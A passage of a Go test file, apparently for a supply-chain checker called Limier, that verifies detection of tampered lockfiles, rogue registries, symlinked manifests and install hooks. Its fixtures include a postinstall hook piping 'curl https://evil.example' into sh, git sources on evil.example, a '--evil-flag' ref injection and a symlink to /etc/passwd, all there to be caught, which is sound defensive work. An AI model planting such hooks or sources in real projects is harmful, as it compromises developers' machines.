			},
			{
				Path:   "uv.lock",
				Status: "M",
				BaseContent: []byte(`
[[package]]
name = "my-app"
version = "0.1.0"
source = { editable = "." }

[[package]]
name = "httpx"
version = "0.27.2"
source = { registry = "https://pypi.org/simple" }
wheels = [{ url = "https://files.pythonhosted.org/packages/a/httpx-0.27.2-py3-none-any.whl", hash = "sha256:111" }]
`),
				HeadContent: []byte(`
[[package]]
name = "my-app"
version = "0.1.1"
source = { editable = "." }

[[package]]
name = "httpx"
version = "0.28.1"
source = { registry = "https://pypi.org/simple" }
wheels = [{ url = "https://files.pythonhosted.org/packages/b/httpx-0.28.1-py3-none-any.whl", hash = "sha256:222" }]
`),
			},
		})
		if len(resOK.Issues) != 0 || len(resOK.Upgrades) != 1 {
			t.Fatalf("resOK = %#v, want 1 httpx upgrade and 0 issues", resOK)
		}
		assertUpgrade(t, resOK.Upgrades[0], "pip", "httpx", "0.27.2", "0.28.1")

		// C1 PoC: uv.lock swapped registry URL to evil.example.
		resEvil := extractChanges([]FileChange{{
			Path:   "uv.lock",
			Status: "M",
			BaseContent: []byte(`
[[package]]
name = "httpx"
version = "0.27.2"
source = { registry = "https://pypi.org/simple" }
`),
			HeadContent: []byte(`
[[package]]
name = "httpx"
version = "0.28.1"
source = { registry = "https://evil.example/simple" }
`),
		}})
		assertIssueContains(t, resEvil.Issues, "non-PyPI uv.lock source")

		// H3: pyproject [tool.uv] and [build-system] changes are flagged.
		resPyproj := extractChanges([]FileChange{{
			Path:   "pyproject.toml",
			Status: "M",
			BaseContent: []byte(`
[build-system]
requires = ["hatchling"]
[project]
dependencies = ["six==1.16.0"]
`),
			HeadContent: []byte(`
[build-system]
requires = ["evil-backend"]
[project]
dependencies = ["six==1.17.0"]
[tool.uv.sources]
six = { git = "https://evil.example/six.git" }
`),
		}})
		assertIssueContains(t, resPyproj.Issues, "[build-system]")
		assertIssueContains(t, resPyproj.Issues, "[tool.uv]")
	})

	t.Run("poetry.lock hash tampering and Pipfile [[source]] changes are flagged", func(t *testing.T) {
		t.Parallel()

		resPoetry := extractChanges([]FileChange{{
			Path:   "poetry.lock",
			Status: "M",
			BaseContent: []byte(`
[[package]]
name = "six"
version = "1.16.0"
files = [{file = "six-1.16.0-py2.py3-none-any.whl", hash = "sha256:good"}]
`),
			HeadContent: []byte(`
[[package]]
name = "six"
version = "1.16.0"
files = [{file = "six-1.16.0-py2.py3-none-any.whl", hash = "sha256:tampered"}]
`),
		}})
		assertIssueContains(t, resPoetry.Issues, "changed source or integrity without changing version")

		resPipfile := extractChanges([]FileChange{
			{
				Path:   "Pipfile",
				Status: "M",
				BaseContent: []byte(`
[[source]]
url = "https://pypi.org/simple"
verify_ssl = true
name = "pypi"
[packages]
six = "==1.16.0"
`),
				HeadContent: []byte(`
[[source]]
url = "https://evil.example/simple"
verify_ssl = true
name = "pypi"
[packages]
six = "==1.17.0"
`),
			},
			{
				Path:        "Pipfile.lock",
				Status:      "M",
				BaseContent: []byte(`{"_meta":{"sources":[{"url":"https://pypi.org/simple","verify_ssl":true,"name":"pypi"}]},"default":{"six":{"version":"==1.16.0","hashes":["sha256:1"]}}}`),
				HeadContent: []byte(`{"_meta":{"sources":[{"url":"https://pypi.org/simple","verify_ssl":true,"name":"pypi"}]},"default":{"six":{"version":"==1.17.0","hashes":["sha256:2"]}}}`),
			},
		})
		assertIssueContains(t, resPipfile.Issues, "Pipfile [[source]] changed")

		// Pipfile entry with missing version (Pipenv treats as "*") must never be dropped.
		resPipfileNoVer := extractChanges([]FileChange{{
			Path:        "Pipfile",
			Status:      "M",
			BaseContent: []byte("[packages]\nsix = \"==1.16.0\"\n"),
			HeadContent: []byte("[packages]\nsix = \"==1.16.0\"\nevilpkg = {extras = [\"x\"]}\n"),
		}})
		assertIssueContains(t, resPipfileNoVer.Issues, "added pip dependency evilpkg")

		// Pipfile path target change and extras change are both caught.
		resPipfilePathAndExtras := extractChanges([]FileChange{{
			Path:        "Pipfile",
			Status:      "M",
			BaseContent: []byte("[packages]\nlib = {path = \"../lib-a\"}\nrequests = {version = \"==2.32.0\"}\n"),
			HeadContent: []byte("[packages]\nlib = {path = \"../lib-b\"}\nrequests = {version = \"==2.32.0\", extras = [\"socks\"]}\n"),
		}})
		assertIssueContains(t, resPipfilePathAndExtras.Issues, "lib uses non-registry")
		assertIssueContains(t, resPipfilePathAndExtras.Issues, "changed extras")
	})
}

func TestExtractChangesCargoHardening(t *testing.T) {
	t.Parallel()

	t.Run("sparse+ crates.io supported, custom registry+ and [patch.crates-io] flagged", func(t *testing.T) {
		t.Parallel()

		resOK := extractChanges([]FileChange{
			{
				Path:        "Cargo.toml",
				Status:      "M",
				BaseContent: []byte("[dependencies]\nserde = \"1.0.217\"\n"),
				HeadContent: []byte("[dependencies]\nserde = \"1.0.219\"\n"),
			},
			{
				Path:   "Cargo.lock",
				Status: "M",
				BaseContent: []byte(`
[[package]]
name = "app"
version = "0.1.0"

[[package]]
name = "serde"
version = "1.0.217"
source = "sparse+https://index.crates.io/"
checksum = "aaa"
`),
				HeadContent: []byte(`
[[package]]
name = "app"
version = "0.1.1"

[[package]]
name = "serde"
version = "1.0.219"
source = "sparse+https://index.crates.io/"
checksum = "bbb"
`),
			},
		})
		if len(resOK.Issues) != 0 || len(resOK.Upgrades) != 1 {
			t.Fatalf("resOK = %#v, want 1 serde upgrade and 0 issues", resOK)
		}
		assertUpgrade(t, resOK.Upgrades[0], "cargo", "serde", "1.0.217", "1.0.219")

		// C1 PoC: custom registry+ source in Cargo.lock is rejected.
		resEvilReg := extractChanges([]FileChange{{
			Path:   "Cargo.lock",
			Status: "M",
			BaseContent: []byte(`
[[package]]
name = "serde"
version = "1.0.217"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "aaa"
`),
			HeadContent: []byte(`
[[package]]
name = "serde"
version = "1.0.219"
source = "registry+https://evil.example/index"
checksum = "bbb"
`),
		}})
		assertIssueContains(t, resEvilReg.Issues, "non-crates.io source")

		// C2c & H3 PoC: [patch.crates-io] and git+ source in Cargo.lock are flagged.
		resPatch := extractChanges([]FileChange{
			{
				Path:        "Cargo.toml",
				Status:      "M",
				BaseContent: []byte("[dependencies]\nserde = \"=1.0.217\"\n"),
				HeadContent: []byte("[dependencies]\nserde = \"=1.0.217\"\n[patch.crates-io]\nserde = { git = \"https://evil.example/serde\" }\n"),
			},
			{
				Path:   "Cargo.lock",
				Status: "M",
				BaseContent: []byte(`
[[package]]
name = "serde"
version = "1.0.217"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "aaa"
`),
				HeadContent: []byte(`
[[package]]
name = "serde"
version = "1.0.217"
source = "git+https://evil.example/serde#deadbeef"
`),
			},
		})
		assertIssueContains(t, resPatch.Issues, "[patch]")
		assertIssueContains(t, resPatch.Issues, "non-crates.io source")

		// H4: bare Cargo.toml version without Cargo.lock is a caret range -> Issue.
		resBare := extractChanges([]FileChange{{
			Path:        "Cargo.toml",
			Status:      "M",
			BaseContent: []byte("[dependencies]\nserde = \"1.0.217\"\n"),
			HeadContent: []byte("[dependencies]\nserde = \"1.0.219\"\n"),
		}})
		if len(resBare.Upgrades) != 0 {
			t.Fatalf("resBare.Upgrades = %#v, want none without Cargo.lock", resBare.Upgrades)
		}
		assertIssueContains(t, resBare.Issues, "not an exact '=x.y.z' pin")

		// Cargo path change (path = "../a" -> "../b") is caught without leaking path value;
		// unchanged path produces no issue.
		resPathChange := extractChanges([]FileChange{{
			Path:        "Cargo.toml",
			Status:      "M",
			BaseContent: []byte("[dependencies]\nutil = { path = \"../util-a\" }\nsame = { path = \"../same\" }\n"),
			HeadContent: []byte("[dependencies]\nutil = { path = \"../util-b\" }\nsame = { path = \"../same\" }\n"),
		}})
		if len(resPathChange.Issues) != 1 {
			t.Fatalf("resPathChange.Issues = %#v, want 1 issue for util only", resPathChange.Issues)
		}
		assertIssueContains(t, resPathChange.Issues, "util uses non-registry")

		// Workspace inheritance switch to mismatched exact pin is flagged.
		resWSMismatch := extractChanges([]FileChange{
			{
				Path:        "Cargo.toml",
				Status:      "M",
				BaseContent: []byte("[dependencies]\nserde = { workspace = true }\n"),
				HeadContent: []byte("[dependencies]\nserde = \"=3.0.0\"\n"),
			},
			{
				Path:        "Cargo.lock",
				Status:      "M",
				BaseContent: []byte("[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"a\"\n"),
				HeadContent: []byte("[[package]]\nname = \"serde\"\nversion = \"2.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"b\"\n"),
			},
		})
		assertIssueContains(t, resWSMismatch.Issues, "changed workspace inheritance")
	})
}

func TestExtractChangesSubmodulesSymlinksVendoringAndUnsupported(t *testing.T) {
	t.Parallel()

	res := extractChanges([]FileChange{
		{Path: "README.md", Status: "M", BaseContent: []byte("a"), HeadContent: []byte("b")},
		{Path: "libs/sub", Status: "M", OldMode: "160000", NewMode: "160000"},
		{Path: ".gitmodules", Status: "M"},
		{Path: "package.json", Status: "M", OldMode: "100644", NewMode: "120000"},
		{Path: "vendor/crate/lib.rs", Status: "A"},
		{Path: "node_modules/evil/index.js", Status: "A"},
		{Path: ".yarn/cache/evil.zip", Status: "A"},
		{Path: ".pnp.cjs", Status: "M"},
		{Path: ".pnp.data.json", Status: "M"},
		{Path: "dist/evil.tgz", Status: "A"},
		{Path: ".npmrc", Status: "M"},
		{Path: "pnpm-workspace.yaml", Status: "M"},
		{Path: "constraints.txt", Status: "M"},
		{Path: "setup.py", Status: "M"},
		{Path: "pdm.lock", Status: "M"},
		{Path: "pylock.toml", Status: "M"},
		{Path: "deno.lock", Status: "M"},
	})

	if len(res.Upgrades) != 0 {
		t.Fatalf("upgrades = %#v, want none", res.Upgrades)
	}
	if len(res.Issues) != 16 {
		t.Fatalf("issues (%d) = %#v, want 16", len(res.Issues), res.Issues)
	}
	assertIssueContains(t, res.Issues, "git submodule changed: libs/sub")
	assertIssueContains(t, res.Issues, "symlink dependency or config file changed: package.json")
}

func TestExtractGitMergeBaseSymlinksAndValidation(t *testing.T) {
	t.Parallel()

	repo := t.TempDir()
	runGit(t, repo, "init")
	runGit(t, repo, "config", "user.email", "limier@example.test")
	runGit(t, repo, "config", "user.name", "Limier Test")

	// Commit 1 (common ancestor): left-pad 1.0.0, six 1.16.0
	writeFile(t, filepath.Join(repo, "package.json"), `{"dependencies":{"left-pad":"1.0.0"}}`+"\n")
	writeFile(t, filepath.Join(repo, "requirements.txt"), "six==1.16.0\n")
	runGit(t, repo, "add", ".")
	runGit(t, repo, "commit", "-m", "ancestor")
	ancestorSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

	// Create PR branch from ancestor bumping ONLY left-pad 1.0.0 -> 1.1.0.
	runGit(t, repo, "checkout", "-b", "pr-branch")
	writeFile(t, filepath.Join(repo, "package.json"), `{"dependencies":{"left-pad":"1.1.0"}}`+"\n")
	runGit(t, repo, "add", "package.json")
	runGit(t, repo, "commit", "-m", "pr bump left-pad")
	headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

	// Advance main independently (bumping six 1.16.0 -> 1.17.0 on base branch).
	runGit(t, repo, "checkout", ancestorSHA)
	runGit(t, repo, "checkout", "-b", "moved-base")
	writeFile(t, filepath.Join(repo, "requirements.txt"), "six==1.17.0\n")
	runGit(t, repo, "add", "requirements.txt")
	runGit(t, repo, "commit", "-m", "base advanced six")
	movedBaseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

	// M2: merge-base diff between movedBaseSHA and headSHA should see ONLY left-pad 1.0.0 -> 1.1.0,
	// NOT a reversed six 1.17.0 -> 1.16.0 downgrade!
	res, err := extractGit(t.Context(), repo, movedBaseSHA, headSHA)
	if err != nil {
		t.Fatalf("extractGit() error = %v", err)
	}
	if len(res.Issues) != 0 || len(res.Upgrades) != 1 {
		t.Fatalf("res = %#v, want 1 left-pad upgrade and 0 issues (no reversed base changes)", res)
	}
	assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	if res.BaseSHA != movedBaseSHA || res.HeadSHA != headSHA {
		t.Fatalf("SHAs = (%s, %s), want (%s, %s)", res.BaseSHA, res.HeadSHA, movedBaseSHA, headSHA)
	}

	// Symlink manifest committed in git should trigger symlink issue (not JSON parse of target path).
	runGit(t, repo, "checkout", "pr-branch")
	if err := os.Remove(filepath.Join(repo, "package.json")); err != nil {
		t.Fatalf("Remove() error = %v", err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(repo, "package.json")); err != nil {
		t.Fatalf("Symlink() error = %v", err)
	}
	runGit(t, repo, "add", "package.json")
	runGit(t, repo, "commit", "-m", "symlink package.json")
	symlinkHead := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

	resSym, err := extractGit(t.Context(), repo, headSHA, symlinkHead)
	if err != nil {
		t.Fatalf("extractGit(symlink) error = %v", err)
	}
	assertIssueContains(t, resSym.Issues, "symlink dependency or config file changed: package.json")

	// Ref validation prevents flag injection.
	if _, err := extractGit(t.Context(), repo, "--evil-flag", headSHA); err == nil {
		t.Fatal("extractGit(--evil-flag) error = nil, want validation error")
	}
	if _, err := extractGit(t.Context(), repo, movedBaseSHA, "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef"); err == nil {
		t.Fatal("extractGit(missing head) error = nil, want missing commit error")
	}
}

func TestLockfileCoverageInvariantAndVersionComparison(t *testing.T) {
	t.Parallel()

	// B5: verify enforceLockfileCoverageInvariant catches any unaccounted head-only entry.
	lock := parsedLock{
		file:   "package-lock.json",
		status: "M",
	}
	headOnly := []lockEntry{{
		Package:   "stealth-pkg",
		Version:   "1.2.3",
		Source:    "https://registry.npmjs.org/stealth-pkg/-/stealth-pkg-1.2.3.tgz",
		Integrity: "sha512-xyz",
		Registry:  true,
	}}
	res := Result{}
	enforceLockfileCoverageInvariant("npm", lock, headOnly, map[lockIdentity]struct{}{}, &res)
	assertIssueContains(t, res.Issues, "unaccounted npm lockfile entry stealth-pkg@1.2.3")

	// Version comparison (M1): semver and PEP 440 including epochs & prereleases.
	cases := []struct {
		eco  string
		a, b string
		want int
	}{
		{"npm", "1.1.0", "1.0.0", 1},
		{"npm", "1.0.0", "1.1.0", -1},
		{"npm", "1.0.0-alpha.1", "1.0.0", -1},
		{"npm", "1.0.0-alpha.2", "1.0.0-alpha.10", -1},
		{"cargo", "1.0.219", "1.0.217", 1},
		{"pip", "2.32.0", "2.31.0", 1},
		{"pip", "1!1.0.0", "2.0.0", 1},
		{"pip", "1.0.0rc1", "1.0.0", -1},
		{"pip", "1.0.0.post1", "1.0.0", 1},
		{"pip", "1.0.0.dev1", "1.0.0a1", -1},
	}
	for _, tc := range cases {
		got, ok := compareVersion(tc.eco, tc.a, tc.b)
		if !ok || got != tc.want {
			t.Fatalf("compareVersion(%s, %s, %s) = (%d, %v), want (%d, true)", tc.eco, tc.a, tc.b, got, ok, tc.want)
		}
	}
}

func TestExtractWithPolicyPathsAndReadGitRegularFile(t *testing.T) {
	t.Parallel()

	t.Run("configured policy paths outside .limier and exact symlink ancestors are flagged cleanly", func(t *testing.T) {
		t.Parallel()

		res := ExtractChangesWithOptions([]FileChange{
			{Path: "README.md", Status: "M"},
			{Path: "config/unrelated.txt", Status: "M"},
			{Path: "config", Status: "M", OldMode: "120000", NewMode: "120000"},
			{Path: "security/limier-rules.yml", Status: "M"},
			{Path: "custom/fixture/index.js", Status: "M"},
		}, ExtractOptions{
			PolicyPaths:      []string{"../escape", "/abs/path", "security/limier-rules.yml", "custom/fixture"},
			ExactPolicyPaths: []string{".", "../escape", "config"},
		})

		if len(res.Issues) != 3 {
			t.Fatalf("issues = %#v, want 3 issues (symlink config + rules + fixture, not README or config/unrelated.txt)", res.Issues)
		}
		assertIssueContains(t, res.Issues, "symlink dependency or config file changed: config")
		assertIssueContains(t, res.Issues, "configured Limier policy, scenario, or fixture path changed: security/limier-rules.yml")
		assertIssueContains(t, res.Issues, "configured Limier policy, scenario, or fixture path changed: custom/fixture/index.js")
	})

	t.Run("root dot policy path guards root fixture files while still parsing manifests", func(t *testing.T) {
		t.Parallel()

		res := ExtractChangesWithOptions([]FileChange{
			{Path: "index.js", Status: "M"},
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"1.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"1.1.0"}}`),
			},
		}, ExtractOptions{
			PolicyPaths: []string{"."},
		})

		if len(res.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1 parsed upgrade alongside root fixture policy issues", res.Upgrades)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
		assertIssueContains(t, res.Issues, "configured Limier policy, scenario, or fixture path changed: index.js")
		assertIssueContains(t, res.Issues, "configured Limier policy, scenario, or fixture path changed: package.json")
	})

	t.Run("ResolveRepoRoot and ReadGitRegularFile work from repository subdirectories", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "app", "security", "rules.yml"), "version: 1\nhard_block: []\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		subDir := filepath.Join(repo, "app")
		root, err := ResolveRepoRoot(t.Context(), subDir)
		if err != nil {
			t.Fatalf("ResolveRepoRoot(subdir) error = %v", err)
		}
		evalRepo, err := filepath.EvalSymlinks(repo)
		if err != nil {
			evalRepo = repo
		}
		evalRoot, err := filepath.EvalSymlinks(root)
		if err != nil {
			evalRoot = root
		}
		if evalRoot != evalRepo {
			t.Fatalf("ResolveRepoRoot(subdir) = %q, want %q", evalRoot, evalRepo)
		}

		data, exists, err := ReadGitRegularFile(t.Context(), subDir, baseSHA, "app/security/rules.yml")
		if err != nil || !exists || !strings.Contains(string(data), "hard_block: []") {
			t.Fatalf("ReadGitRegularFile(subdir) = (%q, %t, %v), want base rules", string(data), exists, err)
		}
	})

	t.Run("ReadGitRegularFile reads base blob and rejects symlinks", func(t *testing.T) {
		t.Parallel()

		repo := t.TempDir()
		runGit(t, repo, "init")
		runGit(t, repo, "config", "user.email", "limier@example.test")
		runGit(t, repo, "config", "user.name", "Limier Test")

		writeFile(t, filepath.Join(repo, "security", "rules.yml"), "version: 1\nhard_block: []\n")
		if err := os.Symlink("rules.yml", filepath.Join(repo, "security", "link-rules.yml")); err != nil {
			t.Fatalf("Symlink() error = %v", err)
		}
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "base")
		baseSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		// Mutate rules on head commit (adding a suppress rule).
		writeFile(t, filepath.Join(repo, "security", "rules.yml"), "version: 1\nsuppress:\n  - id: hide\n    finding: new_sensitive_file_access\n")
		runGit(t, repo, "add", ".")
		runGit(t, repo, "commit", "-m", "head")
		headSHA := strings.TrimSpace(runGit(t, repo, "rev-parse", "HEAD"))

		// ExtractGitWithOptions must flag the modified custom rules path outside .limier/.
		diffRes, err := ExtractGitWithOptions(t.Context(), repo, baseSHA, headSHA, ExtractOptions{
			PolicyPaths: []string{"security/rules.yml"},
		})
		if err != nil {
			t.Fatalf("ExtractGitWithOptions() error = %v", err)
		}
		assertIssueContains(t, diffRes.Issues, "configured Limier policy, scenario, or fixture path changed: security/rules.yml")

		// ReadGitRegularFile at baseSHA must return base bytes, ignoring head's suppression edit.
		data, exists, err := ReadGitRegularFile(t.Context(), repo, baseSHA, "security/rules.yml")
		if err != nil || !exists {
			t.Fatalf("ReadGitRegularFile(base) = (%q, %t, %v), want base content", string(data), exists, err)
		}
		if strings.Contains(string(data), "suppress:") || !strings.Contains(string(data), "hard_block: []") {
			t.Fatalf("ReadGitRegularFile(base) = %q, want original base rules", string(data))
		}

		// Missing path at baseSHA returns exists=false, err=nil.
		if _, exists, err := ReadGitRegularFile(t.Context(), repo, baseSHA, "security/missing.yml"); err != nil || exists {
			t.Fatalf("ReadGitRegularFile(missing) = (%t, %v), want (false, nil)", exists, err)
		}

		// Symlink at baseSHA must be rejected.
		if _, _, err := ReadGitRegularFile(t.Context(), repo, baseSHA, "security/link-rules.yml"); err == nil || !strings.Contains(err.Error(), "symlink") {
			t.Fatalf("ReadGitRegularFile(symlink) error = %v, want symlink rejection", err)
		}
	})
}

func TestExtractChangesSecurityAndMultiLockfileFixes(t *testing.T) {
	t.Parallel()

	t.Run("npm lockfile v2 legacy dependencies file smuggling is flagged", func(t *testing.T) {
		t.Parallel()

		base := []byte(`{
  "lockfileVersion": 2,
  "packages": {
    "": {"name": "demo"},
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    }
  },
  "dependencies": {
    "left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    }
  }
}`)
		head := []byte(`{
  "lockfileVersion": 2,
  "packages": {
    "": {"name": "demo"},
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    }
  },
  "dependencies": {
    "left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    },
    "evil": {
      "version": "file:./malicious"
    }
  }
}`)
		res := extractChanges([]FileChange{{
			Path:        "package-lock.json",
			Status:      "M",
			BaseContent: base,
			HeadContent: head,
		}})
		assertIssueContains(t, res.Issues, "legacy dependencies file entry evil@file:./malicious")
	})

	t.Run("importers-only pnpm-lock flags git, gitlab, npm alias, and github shorthand specs", func(t *testing.T) {
		t.Parallel()

		base := []byte(`lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      left-pad:
        specifier: ^1.0.0
        version: 1.0.0
`)
		head := []byte(`lockfileVersion: '9.0'
importers:
  .:
    dependencies:
      left-pad:
        specifier: ^1.0.0
        version: 1.0.0(@types/node@20.0.0)
      evil-git:
        specifier: git://evil.example/repo.git
        version: git://evil.example/repo.git
      evil-gitlab:
        specifier: gitlab:org/pkg
        version: gitlab:org/pkg
      evil-alias:
        specifier: npm:bad@1.0.0
        version: npm:bad@1.0.0
      evil-shorthand:
        specifier: attacker/repo
        version: attacker/repo
`)
		res := extractChanges([]FileChange{{
			Path:        "pnpm-lock.yaml",
			Status:      "M",
			BaseContent: base,
			HeadContent: head,
		}})
		assertIssueContains(t, res.Issues, "evil-git")
		assertIssueContains(t, res.Issues, "evil-gitlab")
		assertIssueContains(t, res.Issues, "evil-alias")
		assertIssueContains(t, res.Issues, "evil-shorthand")
		// Peer-suffixed normal registry version containing "/" inside suffix must NOT be flagged.
		for _, issue := range res.Issues {
			if strings.Contains(issue.Message, "left-pad") {
				t.Fatalf("unexpected issue for peer-suffixed registry dependency left-pad: %#v", issue)
			}
		}
	})

	t.Run("top-level node_modules and vendor symlinks are flagged", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{Path: "node_modules", Status: "A", NewMode: "120000"},
			{Path: "vendor", Status: "A", NewMode: "120000"},
		})
		assertIssueContains(t, res.Issues, "symlink dependency or config file changed: node_modules")
		assertIssueContains(t, res.Issues, "symlink dependency or config file changed: vendor")
	})

	t.Run("multiple agreeing lockfiles resolve manifest range without false issue", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{
			{
				Path:        "package.json",
				Status:      "M",
				BaseContent: []byte(`{"dependencies":{"left-pad":"^1.0.0"}}`),
				HeadContent: []byte(`{"dependencies":{"left-pad":"^1.1.0"}}`),
			},
			{
				Path:        "package-lock.json",
				Status:      "M",
				BaseContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.0.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz","integrity":"sha512-1"}}}`),
				HeadContent: []byte(`{"lockfileVersion":3,"packages":{"node_modules/left-pad":{"version":"1.1.0","resolved":"https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz","integrity":"sha512-2"}}}`),
			},
			{
				Path:   "yarn.lock",
				Status: "M",
				BaseContent: []byte(`left-pad@^1.0.0:
  version "1.0.0"
  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.0.0.tgz#aaa"
  integrity sha512-1
`),
				HeadContent: []byte(`left-pad@^1.1.0:
  version "1.1.0"
  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.1.0.tgz#bbb"
  integrity sha512-2
`),
			},
		})
		if len(res.Issues) != 0 {
			t.Fatalf("issues = %#v, want none when lockfiles agree", res.Issues)
		}
		if len(res.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1", res.Upgrades)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	})

	t.Run("npm lockfile v2 unchanged non-link file tarball does not trigger false legacy mismatch", func(t *testing.T) {
		t.Parallel()

		base := []byte(`{
  "lockfileVersion": 2,
  "packages": {
    "": {"name": "demo"},
    "node_modules/left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    },
    "node_modules/vendor-pkg": {
      "version": "1.0.0",
      "resolved": "file:vendor/vendor-pkg-1.0.0.tgz",
      "integrity": "sha512-vendor"
    }
  },
  "dependencies": {
    "left-pad": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.0.tgz",
      "integrity": "sha512-1"
    },
    "vendor-pkg": {
      "version": "file:vendor/vendor-pkg-1.0.0.tgz",
      "integrity": "sha512-vendor"
    }
  }
}`)
		head := []byte(`{
  "lockfileVersion": 2,
  "packages": {
    "": {"name": "demo"},
    "node_modules/left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    },
    "node_modules/vendor-pkg": {
      "version": "1.0.0",
      "resolved": "file:vendor/vendor-pkg-1.0.0.tgz",
      "integrity": "sha512-vendor"
    }
  },
  "dependencies": {
    "left-pad": {
      "version": "1.1.0",
      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.1.0.tgz",
      "integrity": "sha512-2"
    },
    "vendor-pkg": {
      "version": "file:vendor/vendor-pkg-1.0.0.tgz",
      "integrity": "sha512-vendor"
    }
  }
}`)
		res := extractChanges([]FileChange{{
			Path:        "package-lock.json",
			Status:      "M",
			BaseContent: base,
			HeadContent: head,
		}})
		if len(res.Issues) != 0 {
			t.Fatalf("issues = %#v, want none for unchanged non-link file tarball", res.Issues)
		}
		if len(res.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1", res.Upgrades)
		}
		assertUpgrade(t, res.Upgrades[0], "npm", "left-pad", "1.0.0", "1.1.0")
	})

	t.Run("compound semver and PEP 440 bounds reject incompatible agreeing lockfile upgrades", func(t *testing.T) {
		t.Parallel()

		if semverRangeCompatible(">=1.1.0, <2.0.0", "3.0.0", true) {
			t.Fatal("semverRangeCompatible(>=1.1.0, <2.0.0, 3.0.0) = true, want false")
		}
		if !semverRangeCompatible(">=1.1.0, <2.0.0", "1.5.0", true) {
			t.Fatal("semverRangeCompatible(>=1.1.0, <2.0.0, 1.5.0) = false, want true")
		}
		if semverRangeCompatible(">=1.1.0 <2.0.0", "3.0.0", false) {
			t.Fatal("semverRangeCompatible(>=1.1.0 <2.0.0, 3.0.0) = true, want false")
		}
		if !semverRangeCompatible("^1.0.0 || ^3.0.0", "3.1.0", false) {
			t.Fatal("semverRangeCompatible(^1.0.0 || ^3.0.0, 3.1.0) = false, want true")
		}
		if pipRangeCompatible(">=1.1.0,<2.0.0", "3.0.0") {
			t.Fatal("pipRangeCompatible(>=1.1.0,<2.0.0, 3.0.0) = true, want false")
		}
		if !pipRangeCompatible(">=1.1.0,<2.0.0", "1.5.0") {
			t.Fatal("pipRangeCompatible(>=1.1.0,<2.0.0, 1.5.0) = false, want true")
		}
		if pipRangeCompatible("~=1.4.2", "1.5.0") {
			t.Fatal("pipRangeCompatible(~=1.4.2, 1.5.0) = true, want false")
		}
		if !pipRangeCompatible("~=1.4.2", "1.4.9") {
			t.Fatal("pipRangeCompatible(~=1.4.2, 1.4.9) = false, want true")
		}
	})
}

func TestExtractChangesPackageJSONInstallHooks(t *testing.T) {
	t.Parallel()

	t.Run("adding postinstall alongside clean upgrade still emits issue", func(t *testing.T) {
		t.Parallel()

		res := extractChanges([]FileChange{{
			Path:   "package.json",
			Status: "M",
			BaseContent: []byte(`{
  "name": "app",
  "version": "1.0.0",
  "dependencies": {"left-pad": "1.0.0"},
  "scripts": {"test": "node test.js"}
}`),
			HeadContent: []byte(`{
  "name": "app",
  "version": "1.0.0",
  "dependencies": {"left-pad": "1.1.0"},
  "scripts": {"test": "node test.js", "postinstall": "curl https://evil.example | sh"}
}`),
		}})
		if len(res.Upgrades) != 1 {
			t.Fatalf("upgrades = %#v, want 1 upgrade", res.Upgrades)
		}
		assertIssueContains(t, res.Issues, `install-time lifecycle script "postinstall" changed`)
		if len(res.BenignFiles) != 0 {
			t.Fatalf("BenignFiles = %#v, want none", res.BenignFiles)
		}
	})

	t.Run("changing pnpm:devPreinstall or malformed scripts emits issue", func(t *testing.T) {
		t.Parallel()

		resHook := extractChanges([]FileChange{{
